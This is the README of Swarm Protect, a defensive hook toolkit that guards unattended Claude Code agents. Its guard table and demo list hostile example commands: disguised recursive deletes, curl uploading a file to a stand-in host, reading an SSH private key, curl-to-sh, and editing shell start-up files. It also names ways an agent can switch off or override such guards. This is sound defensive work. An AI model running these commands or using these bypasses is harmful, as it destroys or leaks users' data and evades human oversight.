<img src=".claude-plugin/icon.png" alt="" width="72" align="right">

# Swarm Protect

Protection for unsupervised AI agents. Works with Claude Code today.

[![checks](https://github.com/marliechorgan/swarm-protect/actions/workflows/checks.yml/badge.svg)](https://github.com/marliechorgan/swarm-protect/actions/workflows/checks.yml)

An AI agent on your machine can delete a folder, discard a branch or copy a private key in one line. Swarm Protect puts a wall of small guards around it. Each one watches for one kind of damage, and stops it before it happens.

<img src="docs/img/wall.svg" width="100%" alt="An agent in the middle tries to delete files, send them out, open a port, rewrite its own rules, discard git work and wipe databases. The guard that watches each kind of action stops it. Allowed actions run. Blocked ones tell the agent a safe way to go on, and are logged on your own machine.">

**Who it's for:** people who let Claude Code run on their own machine with few permission prompts, or unattended. If every session already runs in a container you can throw away, you need this less.

**Try it first.** This reads the shell commands in your own recent Claude Code sessions and prints how many each guard would have blocked. It prints counts only, runs none of the commands and installs nothing. It prints nothing until it has finished: allow a few minutes for every thousand commands, longer on a busy machine.

```bash
git clone https://github.com/marliechorgan/swarm-protect
bash swarm-protect/setup.sh replay --days 7
```

**Install** it as a Claude Code plugin, then restart Claude Code. This fetches the plugin from this repo on GitHub, not from your clone:

```bash
bash swarm-protect/setup.sh install
```

**Remove** it. Your settings file stays; Claude Code deletes the plugin's log of blocks with the plugin:

```bash
bash swarm-protect/setup.sh uninstall
```

**Needs** bash, python3 and Claude Code 2.1.295 or later. On an older Claude Code the guards still block, but one that crashes or times out lets the command through. Used daily on macOS; on Linux only the automatic checks run. Not tested on Windows.

## Why it exists

It comes from running a team of AI coding agents every day without reading the code they write. If you don't read the code, trust has to come from what is around the model. That takes three things:

<img src="docs/img/swarm.svg" width="100%" alt="You give a job to a lead agent, which briefs three workers. A fresh checker that did not do the work passes it to you or sends it back. Swarm Protect stands around all of them, between the agents and your files, git history, keys and network.">

1. **Something that stops it.** Swarm Protect is this part.
2. **A way of working,** written down, so each agent does the job the way you would.
3. **Checks** by something that didn't do the work.

Parts 2 and 3 are yours to bring; the [claude-setup](https://github.com/marliechorgan/claude-setup) repo has skills for both.

## What it lets you do

- **Leave agents running.** Ordinary work goes through. The kinds of damage in the picture above are refused, whether or not you are watching.
- **Run many at once.** Every Claude Code session on the machine passes the same guards, and so does every helper agent a session starts.
- **Change models freely.** The guards read the action, not the model, so a new or untrusted one meets the same wall.
- **Keep the job moving.** A refusal names a safe next step, so the agent can carry on without you.

It is not a sandbox, and it never approves anything: Claude Code's own permission prompts work as before. What it misses is in [Known limits](#known-limits).

## How it works

<img src="docs/img/gate.svg" width="100%" alt="Claude Code is about to run a command. A hook hands it over as text. A wrapper checks the guard file is whole. The guards judge the command as written, then its plain spelling. Allowed commands carry on. Blocked ones go back to Claude with the reason and a safe next step, and are logged.">

The guards judge what a command would do, not how it is spelled. A command hidden behind a variable, quoting, a wrapper or `sh -c` is followed to what it runs. No model is called: each guard is a script that gives the same answer every time.

Here is one real block. The grey and yellow text is the guard's own output:

<img src="docs/demo.svg" width="860" alt="Claude runs rm -rf ./build and it is allowed. Claude then runs {rm,-rf,~/Documents}, which the shell reads as rm -rf ~/Documents. command-guard blocks it, shows the plain command, and tells Claude to leave the folder in place or ask the person.">

One guard faces the other way. `ingress-guard` reads what comes back from the web, and flags text a person can't see.

## Does it work?

The guards are attacked every night by a program that invents new disguises for dangerous commands.

<img src="docs/img/nightly.svg" width="100%" alt="A nightly loop writes new attacks, proves each one does real damage in a sealed container, runs them at the guards, and fixes what got past. Over five scored nights 15 of 705 got past these guards, and 312 of 705 got past a plain list of banned commands.">

The guards pass their own 3,110 test cases, which proves little. These results count for more, and each says who wrote the test:

| Test, and who wrote it | These guards | A plain list of banned command names |
|---|---|---|
| Disguised attacks, new each night, from the maintainer's own attack program (five scored nights on 0.6.1, December 2026) | stopped 690 of 705 | 393 of 705 |
| Harmless look-alikes from the same nights | blocked 0 of 197 | 90 of 197 |
| [harness-hook-probe](https://github.com/cdvel/harness-hook-probe), by an independent author (0.6.1) | stopped 49 of 63 | not run |
| Three outside benchmarks, 264 harmful commands (0.5.0) | stopped 132 | 131 of the 250 it could be scored on |
| The same benchmarks, 147 harmless commands | blocked 4 | 47 of the 145 it could be scored on |

- **Half the harmful commands in the outside benchmarks get through.** Of those 132 misses, 124 are damage the guards don't claim to cover (cloud and database commands, killing processes, other tools' own files) and 8 are known limits. `remote-data-guard` was added after that run and covers the cloud and database ones; the benchmarks have not been scored again. That sorting is the maintainer's; [every one is listed](docs/scoreboard.md) with its reason, so you can disagree.
- **All 15 nightly misses are one shape,** allowed on purpose: new text written over a file in a protected folder.
- **The nightly numbers are the maintainer's own,** and the attack program is not in this repo. Each attack is first run in a sealed container to prove it does the damage.

Every night's score, how the attacks are made, and the fix that looked good but proved little: [docs/evidence.md](docs/evidence.md).

## The guards

| Guard | Stops | Example it blocks |
|---|---|---|
| `command-guard` | Recursive, forced or batch deletes, moves over, truncation and wiping outside the session folder and temp, and anything that deletes, moves away or empties a protected folder. Also disk, partition and power commands, deleting backups, and download-and-run (`curl … \| sh`) | `X=rm; $X -rf ~/Documents` |
| `git-guard` | Git commands that destroy work: `reset --hard`, `clean -f`, `checkout .`, `restore .`, `stash drop/clear`, `push --force`, `branch -D` | `git reset --hard` |
| `egress-guard` | Sending local data to a host you haven't allowed, with curl, wget, `nc`, `scp` or `rsync` | `curl -d @notes.txt https://example.net/in` |
| `credential-guard` | Reading or copying private key files and cloud credential files. Using a key (`ssh -i`, `ssh-add`) stays allowed | `cat ~/.ssh/id_ed25519` |
| `remote-data-guard` | Destroying cloud resources or wiping a database: `terraform destroy`, `aws`, `gcloud`, `az`, `kubectl` and other tools' deletes, `DROP`, `TRUNCATE`, `DELETE` with no `WHERE`, Docker volumes. A database shown to be on your own machine is left alone | `terraform destroy -auto-approve` |
| `config-guard` | The agent changing its own rules (Claude settings, hooks, agents, skills, `CLAUDE.md`, shell start-up files, SSH config, git hooks) or writing secret files (`.env`, keys) | `echo 'alias ls=true' >> ~/.zshrc` |
| `listen-bind-guard` | Dev servers and tunnels exposed beyond your machine | `npm run dev -- --host 0.0.0.0` |
| `icloud-walk-guard` | macOS only: searches that walk into iCloud-synced folders and download evicted files again | `du -sh ~` |
| `ingress-guard` | Hidden instructions in fetched content: invisible Unicode, tag characters, bidirectional controls. It strips or flags them and never blocks | a web page with invisible text |

A wrapper, `guard-run`, runs each guard and logs what it blocked. It refuses the call if a guard file is missing or damaged, so a broken guard cannot fail silently.

Which tools each guard runs on, every spelling it follows, and what stays allowed: [docs/guards.md](docs/guards.md).

## How it compares

From each project's own README and docs, and the Claude Code docs, read on 20 December 2026. This compares what they say, not how they score.

| | This project | [dcg](https://github.com/Dicklesworthstone/destructive_command_guard) | [cc-safety-net](https://github.com/kenryu42/claude-code-safety-net) | Claude Code's own [sandbox](https://code.claude.com/docs/en/sandboxing) and [auto mode](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default) |
|---|---|---|---|---|
| **Covers** | Deletes, git, uploads, private keys, the agent's own rules, open ports, hidden text in web pages, and cloud and database deletes | Deletes, git and disks by default. "50+ Security Packs" you can switch on: "Databases, Kubernetes, Docker, AWS/GCP/Azure, Terraform, and more" | "Destructive commands and access to secrets such as SSH keys and `.env` files", in the shell and in file tools. Rulebooks you can add for Terraform, AWS, gcloud and Azure | Sandbox: limits where shell commands can write and which hosts they reach. Auto mode: a model reviews each action, including force pushes, `git reset --hard`, cloud deletes and `terraform destroy` |
| **Works with** | Claude Code only | Claude Code, Codex, Gemini CLI, Copilot CLI, Cursor and more; also Windows | 16 coding agents, on macOS, Linux and Windows | Claude Code. Sandbox: macOS, Linux and WSL2 |
| **Install** | Clone, then run a script | `brew install dicklesworthstone/tap/dcg`, then `dcg install` | `npx -y cc-safety-net@latest install` (Node.js 22 or later) | Built in. The sandbox "is off until you turn it on"; auto mode is the starting mode from 2.1.283 |
| **Can the agent switch it off?** | As a plugin, yes, if it is determined to. With the [managed install](managed/) (macOS, your admin password), no session can | Its README says "a determined attacker can bypass this hook", and lists `DCG_BYPASS=1` and deleting the hook from the settings file as ways round it | Its policy file is protected from the agent; [its docs](https://ccsafetynet.com/docs/guides/known-limitations) say custom rule files are not | Sandbox: it "isn't a security boundary". Claude can rerun a command outside it, in auto mode without asking you, unless you turn on strict mode |
| **Are its misses published?** | Yes: [every miss on three outside benchmarks](docs/scoreboard.md), and [the known limits](docs/limits.md) | Limits, in its [README](https://github.com/Dicklesworthstone/destructive_command_guard#inherent-limitations); no miss rate there | Limits, [in detail](https://ccsafetynet.com/docs/guides/known-limitations); no miss rate there | Auto mode: yes. Anthropic [reported](https://www.anthropic.com/research/claude-code-auto-mode) in March 2026 that it missed 17% of 52 real overeager actions |

**Pick one of the others** if you use an agent other than Claude Code or want a one-line install. cc-safety-net also stops reads of `.env` files and reads made with Claude's file tools, which this project does not. **Pick this one** if you want uploads to unlisted hosts refused by default, or guards that an unattended session cannot switch off.

**Expect it to refuse some ordinary work.** Of 412 commands from [NL2Bash](https://github.com/TellinaTool/nl2bash), a public set of shell one-liners, that changed nothing when run in a container, it blocks 50. Try it on your own commands first: that number is the one that matters.

Any hook can be put in managed settings by hand; what this project adds is the installer and the checks around it. These layers also stack: auto mode and the sandbox can stay on.

## Install, update, remove

Run these from the cloned folder.

| To | Plugin | Plugin and the macOS managed copy |
|---|---|---|
| Install | `bash setup.sh install` | `bash setup.sh install --managed` |
| Update | `bash setup.sh update` | `bash setup.sh update --managed` |
| Remove | `bash setup.sh uninstall` | `bash setup.sh uninstall --managed` |

Install adds two entries to `~/.claude/settings.json`, the marketplace and the plugin; the hooks stay inside the plugin. To install the copy you cloned and read instead of the one on GitHub, run `CLAUDE_SAFETY_SOURCE="$PWD" bash setup.sh install`.

Install and update end in a self-test and exit non-zero if a guard fails it. The self-test hands each guard one harmless and one must-block sample, plus one re-spelled delete that only the second look catches.

A plugin's hooks can be switched off by a determined agent. The `--managed` forms close that on macOS: they install a root-owned copy that no session can turn off. They need your password and your own terminal, not a Claude session. See [managed/](managed/).

Three more commands, all read-only:

- `bash setup.sh doctor` prints every place a guard is wired, each hook's timeout and failure setting, and flags a guard that runs twice or a missing file.
- `bash setup.sh selftest` runs the self-test alone.
- `bash setup.sh replay --days 7` runs the guards over your own recent commands and prints how many each would have blocked, so you can see the cost before you switch them on. It covers the whole of every session active in those days. It prints counts only, never a command, and leaves out the few extra blocks that come from the second, plain-spelling look. `--unattended` counts with the stricter rules for unattended runs.

Inside Claude Code the install is `/plugin marketplace add marliechorgan/swarm-protect` then `/plugin install safety@swarm-protect`; run `bash setup.sh check` afterwards. Claude can also [install it and walk you through the settings](docs/setup-with-claude.md). This project was called `claude-safety-guards` until December 2026: [how to move](docs/moving-from-claude-safety-guards.md). Coming from the older `claude-setup` plugin: [how to move](docs/moving-from-claude-setup.md).

There is no warn-only mode yet, one that logs what it would block and blocks nothing. [The design for one](docs/trial-mode.md) is written; until it is built, `replay` is the way to see the cost first.

## Settings

Copy `config.example.json` to `~/.config/claude-safety/config.json` and edit it. It holds:

- the folders that must never be deleted, and where deletes are fine
- your agent's control files, and secret file patterns
- the hosts data may be sent to
- the folders iCloud syncs
- the credential files an agent must not read (`credential_paths`; `[]` switches `credential-guard` off)
- the cloud resources and databases an agent may destroy (`remote_delete_allowed`; `"remote_delete_guard": false` switches `remote-data-guard` off)

The example allows no upload hosts. Add one only when the agent genuinely needs to send data there, because a code-hosting or package API also accepts uploads: allowing `api.github.com` lets an agent post any file to a public gist. Every key and its default is in [CONTRACT.md](CONTRACT.md).

**Letting one command through.** A blocked command can be re-run with the prefix `CLAUDE_GUARD_OVERRIDE='why' `, and the reason is logged. Be clear about what this is: Claude writes the commands, so it can add the prefix too. It's a logged speed bump that makes the agent stop and state a reason, not a lock. It is never accepted for the agent's own settings, hooks or instructions (config-guard), or for the hard floors (protected folders, disks, backups).

**Unattended runs.** Set `CLAUDE_SAFETY_UNATTENDED=1` for scheduled and headless runs. All overrides are refused there, because nobody is present to mean them.

## Set it up well

Guards are one layer, and no single layer is enough. The short version:

1. Permission allow and deny lists match text, so they are easy to get round. Use them for fewer prompts, not for safety.
2. Use the managed install on macOS, so an agent cannot switch the guards off.
3. Keep secrets out of files the agent reads, and use a separate, logged-out browser for general browsing.
4. For untrusted work (a stranger's repository, a scraped page you'll act on), use a container or a separate machine account.

All ten layers, weakest first, and what each is good for: [docs/layers.md](docs/layers.md).

## Known limits

An agent that can write and run code can in principle do anything your user account can. Guards raise the cost and catch the common and the accidental. The main things they do not do:

- **A script file is judged by how it is run, not by what is inside it.** The same goes for text built by `sed` or `awk` and piped into `sh`.
- **New text can be written over a file in a protected folder.** `echo x > ~/Documents/notes.txt` is allowed; deleting or emptying the file is refused.
- **One named file can still be deleted.** `rm ~/notes.txt`, with no `-r` or `-f` and outside a protected folder, is ordinary work and is allowed.
- **Cloud and database deletes are read from the command line only.** One made by a script, a `.sql` file or a program's own library is not seen, and neither are deploys. See [the limits](docs/limits.md#cloud-and-database-deletes).
- **Printing a token** (`gh auth token`, `echo $GITHUB_TOKEN`) is not stopped, and `credential-guard` is not wired to Claude's Read tool.
- **Publishing** with `git push` (other than a force-push), `npm publish` or `twine upload` is not judged.
- **Harmless deletes outside the session folder are refused too.** `rm -rf ~/.cache/pip` is blocked until you add the folder to `delete_allowed_roots`.
- **Speed.** A shell command waits roughly 0.15 to 0.2 seconds for the guards. On a machine that is badly overloaded a guard can run out of time, and it then refuses the command, harmless or not.

The full list, with every spelling that is and is not followed: [docs/limits.md](docs/limits.md).

## Test it

`python3 tests/run_cases.py` runs every guard against its test cases. Nothing in a case is ever executed. The other checks, and what is in each folder: [docs/developing.md](docs/developing.md).

## Contributing and licences

Bug reports, guard bypasses and new test cases are the most useful contributions: see [CONTRIBUTING.md](CONTRIBUTING.md), and [SECURITY.md](SECURITY.md) for reporting a way round a guard.

Swarm Protect is an independent project. It is not made or endorsed by Anthropic.

Everything here is MIT ([LICENSE](LICENSE)) except `guards/command-guard.sh`, which is derived from the command-safety rules of [Tura](https://github.com/Tura-AI/tura) and is therefore licensed AGPL-3.0-or-later ([guards/LICENSE-AGPL-3.0.txt](guards/LICENSE-AGPL-3.0.txt)). You can use it freely; if you distribute a modified version, share your changes under the same licence. The list of commands `remote-data-guard` covers was drawn up from [shellfirm](https://github.com/kaplanelad/shellfirm) (Apache-2.0) and [cc-safety-net's rulebooks](https://github.com/cc-safety-net/rulebooks) (MIT); their licences are in [guards/THIRD-PARTY-LICENSES.txt](guards/THIRD-PARTY-LICENSES.txt).
